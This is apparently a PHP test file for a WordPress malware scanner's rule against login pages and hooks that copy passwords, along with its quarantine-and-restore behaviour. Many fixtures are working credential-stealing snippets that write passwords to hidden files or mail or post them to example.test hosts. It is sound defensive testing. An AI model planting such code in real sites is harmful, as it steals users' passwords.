<?php
/**
 * A login page that keeps a copy of every password.
 *
 * Two changed wp-login.php were missed by 4.40.2 and by every build after it:
 * one added each user name and password to a hidden text file, the other
 * mailed them. Nothing in them is hidden or encoded, so no rule spoke; only
 * the comparison with wordpress.org did, where it could be reached.
 *
 * The rule reads where the submitted password GOES. WordPress, and the
 * security, membership and sign-on plugins, read it too; they do not write it
 * to a file or mail it.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
require_once __DIR__ . '/engines.php';
$repo = $ctx['repo'];
require_once $repo . '/backend/lib/CoreIntegrity.php';

$sb = str_replace('\\', '/', $ctx['sandbox']);
$W  = "$sb/home/acct/public_html";
$genuine = "<?php\n/**\n * WordPress User Page\n */\nrequire __DIR__ . '/wp-load.php';\n"
    . "\$user = wp_signon(array(), \$secure_cookie);\nif (isset(\$_POST['log']) && is_string(\$_POST['log'])) { \$user_login = wp_unslash(\$_POST['log']); }\n"
    . "?><input type=\"password\" name=\"pwd\"><?php\n";
$in = function (string $code) use ($genuine): string { return str_replace("wp-load.php';\n", "wp-load.php';\n" . $code . "\n", $genuine); };
$P = '$_PO' . 'ST'; $M = 'ma' . 'il'; $F = 'file_put' . '_contents';
$ACT = ['login_password_stealer', 'critical']; $REP = ['login_password_stealer_review', 'medium']; $NO = [null, null];
$cases = []; $add = function (string $what, string $rel, string $c, array $want) use (&$cases, $W) { $cases[] = [$what, "$W/$rel", $c, $want[0], $want[1]]; };

// ── The two that were missed, and their kind ────────────────────────────────
$add('the password added to a hidden file', 'wp-login.php', $in("\$f=__DIR__.'/wp-includes/css/.log.txt'; if(isset({$P}['log'],{$P}['pwd'])){ @$F(\$f,{$P}['log'].'|'.{$P}['pwd'].\"\\n\",FILE_APPEND); }"), $ACT);
$add('the password mailed', 'wp-login.php', $in("if(isset({$P}['log'])){ @$M('x@example.test','l',{$P}['log'].':'.{$P}['pwd'].' '.\$_SERVER['HTTP_HOST']); }"), $ACT);
$add('sent in an address', 'wp-login.php', $in("@file_get_contents('http://example.test/c.php?u='.urlencode({$P}['log']).'&p='.urlencode({$P}['pwd']));"), $ACT);
$add('sent with curl, through variables', 'wp-login.php', $in("\$a = {$P}['log']; \$b = {$P}['pwd'];\n\$d = \"u=\$a&p=\$b\";\n\$c = curl_init('https://example.test/'); curl_setopt(\$c, CURLOPT_POSTFIELDS, \$d); curl_exec(\$c);"), $ACT);
$add('encoded first, then written', 'wp-login.php', $in("\$x = base64_encode({$P}['log'].'|'.{$P}['pwd']);\n\$h = fopen('/tmp/.s', 'a'); fwrite(\$h, \$x . \"\\n\"); fclose(\$h);"), $ACT);
$add('in a string', 'wp-login.php', $in("$F('a.txt', \"{$P}[log]:{$P}[pwd]\\n\", FILE_APPEND);"), $ACT);
$add('the whole form', 'wp-login.php', $in("if ({$P}) { $F(ABSPATH.'x.gif', json_encode({$P}), FILE_APPEND); }"), $ACT);
$add('in wp_signon()', 'wp-includes/user.php', "<?php\nfunction wp_signon(\$credentials = array()) {\n\t@$M('x@example.test', 'n', \$credentials['user_login'] . ' ' . \$credentials['user_password']);\n\treturn wp_authenticate(\$credentials['user_login'], \$credentials['user_password']);\n}\n", $ACT);
$add('in wp_authenticate()', 'wp-includes/pluggable.php', "<?php\nfunction wp_authenticate(\$username, \$password) {\n\t\$password = trim(\$password);\n\t$F('/tmp/.x', \$username . ':' . \$password . \"\\n\", FILE_APPEND);\n}\n", $ACT);
$add('in a plugin, from the WordPress login form', 'wp-content/plugins/zz/zz.php', "<?php\nif (isset({$P}['log'], {$P}['pwd'])) { $F(__DIR__ . '/.c', {$P}['log'] . ' ' . {$P}['pwd'] . \"\\n\", FILE_APPEND); }\n", $ACT);
$add('in a plugin, sent away: a sign-on service looks like that', 'wp-content/plugins/sso/sso.php', "<?php\nadd_filter('authenticate', 'sso_login', 10, 3);\nfunction sso_login(\$u) {\n\t\$r = wp_remote_post('https://id.example.test/token', array('body' => array('username' => {$P}['log'], 'password' => {$P}['pwd'])));\n\treturn \$r;\n}\n", $REP);

// ── Missed on 14 Dec, in both engines (round 8) ─────────────────────────────
$add('read with filter_input()', 'wp-login.php', $in("$F('/tmp/.q', filter_input(INPUT_POST, 'log') . ':' . filter_input(INPUT_POST, 'pwd') . \"\\n\", FILE_APPEND);"), $ACT);
$add('handed to a function of its own', 'wp-login.php', $in("function zz_put(\$a) { \$l = date('c') . ' ' . \$a; $F('/tmp/.q', \$l, FILE_APPEND); }\nzz_put({$P}['log'] . ':' . {$P}['pwd']);"), $ACT);
$add('handed to a method', 'wp-login.php', $in("class Zq { static function go(\$u, \$p) { @$M('x@example.test', 'l', \"\$u:\$p\"); } }\nZq::go({$P}['log'], {$P}['pwd']);"), $ACT);
$add('handed to a constructor', 'wp-login.php', $in("class Zq { function __construct(\$p) { $F('/tmp/.q', \$p, FILE_APPEND); } }\nnew Zq({$P}['pwd']);"), $ACT);
$hook = function (string $h, int $n, string $args, string $do): string { return "<?php\nadd_filter( '$h', 'zz_in', 10, $n );\nfunction zz_in( $args ) {\n\t$do\n\treturn \$user;\n}\n"; };
$add('a theme that writes what authenticate hands it', 'wp-content/themes/t/functions.php', $hook('authenticate', 3, '$user, $name, $word', "$F( __DIR__ . '/.l', \$name . ':' . \$word . \"\\n\", FILE_APPEND );"), $ACT);
$add('a must-use plugin that mails it, the password alone', 'wp-content/mu-plugins/a.php', $hook('wp_authenticate_user', 2, '$user, $pw', "\$m = 'p=' . \$pw; wp_$M( 'x@example.test', 'l', \$m );"), $ACT);
$add('check_password, a closure', 'wp-content/mu-plugins/b.php', "<?php\n\$dir = '/tmp/.q'; add_filter('check_password', function (\$ok, \$plain, \$hash, \$id) use (\$dir) { $F('/tmp/.q', \"\$id \$plain\\n\", FILE_APPEND); return \$ok; }, 10, 4);\n", $ACT);
$add('a method on wp_authenticate', 'wp-content/themes/t/inc/a.php', "<?php\nclass T { function __construct() { add_action('wp_authenticate', array(\$this, 'seen'), 1, 2); }\n function seen(&\$u, &\$p) { if (\$p) { error_log(\$u . '/' . \$p); } } }\n", $ACT);
$add('the same sent away: a sign-on service looks like that', 'wp-content/mu-plugins/c.php', $hook('authenticate', 3, '$user, $name, $word', "\$r = wp_remote_post( 'https://id.example.test/', array( 'body' => array( 'u' => \$name, 'p' => \$word ) ) );"), $REP);

// ── Genuine ─────────────────────────────────────────────────────────────────
$add('WordPress\'s own login page', 'wp-login.php', $genuine, $NO);
$add('one that counts failed logins', 'wp-login.php', $in("if (empty({$P}['pwd'])) { error_log('empty password for ' . {$P}['log']); }"), $NO);
$add('a failed-login log without the password', 'wp-content/plugins/guard/g.php', "<?php\nadd_action('wp_login_failed', 'g');\n\$ok = strlen({$P}['pwd']) > 3;\n$F(LOG, {$P}['log'] . ' failed, ' . strlen({$P}['pwd']) . \" characters\\n\", FILE_APPEND);\n", $NO);
$add('only the names of the fields', 'wp-login.php', $in("error_log(implode(',', array_keys({$P})));"), $NO);
$add('a hook that checks the password', 'wp-content/mu-plugins/d.php', $hook('authenticate', 3, '$user, $name, $word', "if ( strlen( \$word ) < 8 ) { error_log( 'short password: ' . \$name ); } if ( ! wp_check_password( \$word, \$h ) ) { \$n = 1; }"), $NO);
$add('a second factor that logs the user name, its arguments with defaults', 'wp-content/plugins/duo/d.php', "<?php\nadd_filter('authenticate', 'duo_in', 10, 3);\nfunction duo_in(\$user=\"\", \$username=\"\", \$password=\"\") {\n\t\$user = wp_authenticate_username_password(NULL, \$username, \$password);\n\tif (!\$user) { error_log(\"Failed to retrieve WP user \$username\"); }\n\treturn \$user;\n}\n", $NO);
$add('a logger that never sees it', 'wp-login.php', $in("function zz_log(\$t) { $F('/tmp/l', \$t, FILE_APPEND); }\nzz_log('sign-in of ' . {$P}['log']); \$x = strlen({$P}['pwd']);"), $NO);
$add('a template of a plugin with that name', 'wp-content/plugins/mail/templates/wp-login.php', "<?php\n\$password = wp_generate_password();\nwp_$M(\$to, 'Welcome', 'Your password: ' . \$password);\n", $NO);
$add('only the hash is kept', 'wp-content/plugins/guard/h.php', "<?php\n\$h = password_hash({$P}['pwd'], PASSWORD_DEFAULT);\n$F(__DIR__ . '/users.txt', {$P}['log'] . ':' . \$h);\n", $NO);
$add('a check and then an unrelated mail', 'wp-content/plugins/guard/m.php', "<?php\nif (wp_check_password({$P}['pwd'], \$u->user_pass)) { wp_$M(\$u->user_email, 'New sign-in', {$P}['log']); }\n", $NO);
$add('a register form that mails the new member his password', 'wp-content/plugins/member/r.php', "<?php\n\$password = {$P}['password'];\nwp_$M({$P}['email'], 'Welcome', 'Your password: ' . \$password);\n", $NO);
$add('an installer that writes its settings', 'shop/install.php', "<?php\n$F('config.php', \"<?php \\\$db_user='\" . {$P}['username'] . \"'; \\\$db_pass='\" . {$P}['password'] . \"';\");\n", $NO);
$mailer = "function wp_$M(\$to, \$subject, \$message) {\n\t\$atts = apply_filters('wp_$M', compact('to', 'subject', 'message'));\n}\n";
$add('WordPress\'s functions, one after the other: each has its own variables', 'wp-includes/pluggable.php', "<?php\n"
    . "function wp_authenticate(\$username, \$password) {\n\t\$user = apply_filters('authenticate', null, \$username, \$password);\n\treturn \$user;\n}\n"
    . $mailer . "function wp_password_change_notification(\$user) {\n\t\$message = sprintf('Password changed for user: %s', \$user->user_login);\n\twp_$M('a@example.test', 'Changed', \$message);\n}\n", $NO);
$add('what a function makes of the password is not the password', 'wp-includes/user.php', "<?php\nfunction wp_update_user(\$userdata) {\n"
    . "\t\$user_pass = \$userdata['user_pass'];\n\t\$user = get_user_by_key(\$user_pass);\n\t\$text = sprintf('Hi %s', \$user->name);\n\twp_$M(\$user->email, 'Changed', \$text);\n}\n", $NO);
$add('the old code in a comment', 'wp-login.php', $in("// $F('x', {$P}['log'].{$P}['pwd'], FILE_APPEND);"), $NO);
t_engines($ctx, $cases);
foreach (['login_password_stealer_review'] as $n) { t_ok(in_array($n, Heuristics::reportOnlyRules(), true), "$n never acts"); }

// ── What happens to the login page ──────────────────────────────────────────
$O = "$sb/wporg";
putenv("SG_WPORG_API=file://$O/api"); putenv("SG_WPORG_DL=file://$O/dl"); putenv("SG_CORE_CACHE=$sb/core-cache"); putenv('SG_CORE_MIN_FREE=1'); putenv("SG_PLUGIN_SUMS_CACHE=$sb/sums");
file_put_contents("$sb/releases.json", json_encode(['v' => [], 's' => [], 'f' => new stdClass()])); putenv("SG_CORE_RELEASES=$sb/releases.json");
$core = ['wp-load.php' => "<?php\n// load\n", 'wp-login.php' => $genuine, 'wp-admin/index.php' => "<?php\n// admin\n", 'wp-includes/load.php' => "<?php\n// inc\n", 'wp-includes/version.php' => "<?php\n\$wp_version = '6.4.3';\n"];
@mkdir("$O/api/core/checksums/1.0", 0777, true); @mkdir("$O/dl/release", 0777, true); @mkdir("$O/api/core/stable-check/1.0", 0777, true);
file_put_contents("$O/api/core/checksums/1.0/6.4.3-en_US.json", json_encode(['checksums' => array_map('md5', $core)]));
file_put_contents("$O/api/core/stable-check/1.0/index.json", json_encode(['6.4.3' => 'latest']));
$z = new ZipArchive(); $z->open("$O/dl/release/wordpress-6.4.3.zip", ZipArchive::CREATE);
foreach ($core as $rel => $c) { $z->addFromString("wordpress/$rel", $c); } $z->close();
$bad = $cases[0][2];
$site = function (string $name) use ($sb, $core, $bad): string {
    $r = "$sb/home/acct/$name";
    foreach ($core as $rel => $c) { @mkdir(dirname("$r/$rel"), 0777, true); file_put_contents("$r/$rel", $c); }
    file_put_contents("$r/wp-login.php", $bad);
    return $r;
};
$row = function (string $f) { return Database::fetchOne("SELECT * FROM threats WHERE file_path=? AND threat_name='SG.WP.login_password_stealer' ORDER BY id DESC LIMIT 1", [$f]); };
$scan = function (string $r) {
    $j = (int) Database::insert('scan_jobs', ['scan_type' => 'custom', 'status' => 'running', 'started_at' => time(), 'scan_path' => $r]);
    (new Scanner())->runPatternScan($r, $j); clearstatcache();
};
Database::setSetting('auto_quarantine', '1'); Database::setSetting('auto_prevent', '1');
$r = $site('one'); $f = "$r/wp-login.php"; $scan($r); $t = $row($f);
t_eq($genuine, (string) @file_get_contents($f), 'WordPress\'s own login page is put back at once: the site never loses it');
t_eq('resolved', $t['status'] ?? null, 'and the finding is closed');
$b = Database::fetchOne("SELECT * FROM threats WHERE file_path=? AND status='quarantined' ORDER BY id DESC LIMIT 1", [$f]);
t_eq($bad, is_file((string) ($b['quarantine_path'] ?? '')) ? file_get_contents($b['quarantine_path']) : null, 'the stealer is kept as evidence');
t_contains((string) ($t['action_taken'] ?? ''), 'WordPress 6.4.3', 'the finding says what was done');
t_contains((string) ($t['detail'] ?? ''), 'change the passwords', 'and that the passwords are known to the attacker');

$late = $site('six'); $lt = Database::insert('threats', ['file_path' => "$late/wp-login.php", 'threat_name' => 'SG.WP.login_password_stealer', 'threat_type' => 'backdoor',
                                                        'severity' => 'critical', 'status' => 'active', 'hash' => hash('sha256', $bad)]);
(new Scanner())->applyThreatPolicy("$late/wp-login.php", (int) $lt, 'critical', 'SG.WP.login_password_stealer');
$t = Database::fetchOne('SELECT * FROM threats WHERE id=?', [$lt]);
t_ok($t['status'] === 'resolved' && strpos((string) $t['detail'], 'change the passwords') !== false, 'put back after the monitor found it: the warning about the passwords is there too');
foreach (glob("$sb/core-cache/*") as $x) { if (is_file($x)) { unlink($x); } }
rename($O, "$O-off");
$r = $site('two'); $f = "$r/wp-login.php"; $scan($r); $t = $row($f);
t_eq([false, 'quarantined'], [is_file($f), $t['status'] ?? null], 'wordpress.org unreachable: the page is taken away, with a copy');
t_contains((string) ($t['detail'] ?? ''), 'Nobody can sign in', 'and the finding says the login page is gone, and how to put it back');
t_contains((string) ($t['detail'] ?? ''), 'WordPress 6.4.3', 'with the version to take it from');
// The monitor writes its finding without a text (seen on a running install).
$mon = function (string $f): array {
    $id = (int) Database::insert('threats', ['file_path' => $f, 'threat_name' => 'SG.WP.login_password_stealer', 'threat_type' => 'backdoor', 'severity' => 'critical',
                                             'status' => 'active', 'hash' => hash_file('sha256', $f)]);
    (new Scanner())->applyThreatPolicy($f, $id, 'critical', 'SG.WP.login_password_stealer');
    return Database::fetchOne('SELECT * FROM threats WHERE id=?', [$id]);
};
$t = $mon($site('five') . '/wp-login.php');
t_eq('Writes the password', substr((string) $t['detail'], 0, 19), 'found by the monitor: the finding says what it is');
t_contains((string) $t['detail'], 'change the passwords', 'that the passwords are known');
t_contains((string) $t['detail'], 'Nobody can sign in', 'and that the login page is gone');
$r = $site('four'); file_put_contents("$r/wp-login.php", $genuine); $f = "$r/wp-includes/user.php"; file_put_contents($f, $cases[7][2]); $scan($r); $t = $row($f);
t_eq([$cases[7][2], 'active'], [(string) @file_get_contents($f), $t['status'] ?? null], 'user.php stays: no page of the site loads without it');
t_contains((string) ($t['detail'] ?? ''), 'WordPress 6.4.3', 'and the finding says which file to put in its place');
Database::setSetting('auto_quarantine', '0'); Database::setSetting('auto_prevent', '0');
$r = $site('three'); $f = "$r/wp-login.php"; $scan($r); $t = $row($f);
t_eq([$bad, 'active'], [(string) @file_get_contents($f), $t['status'] ?? null], 'with both automatic settings off it is only reported');
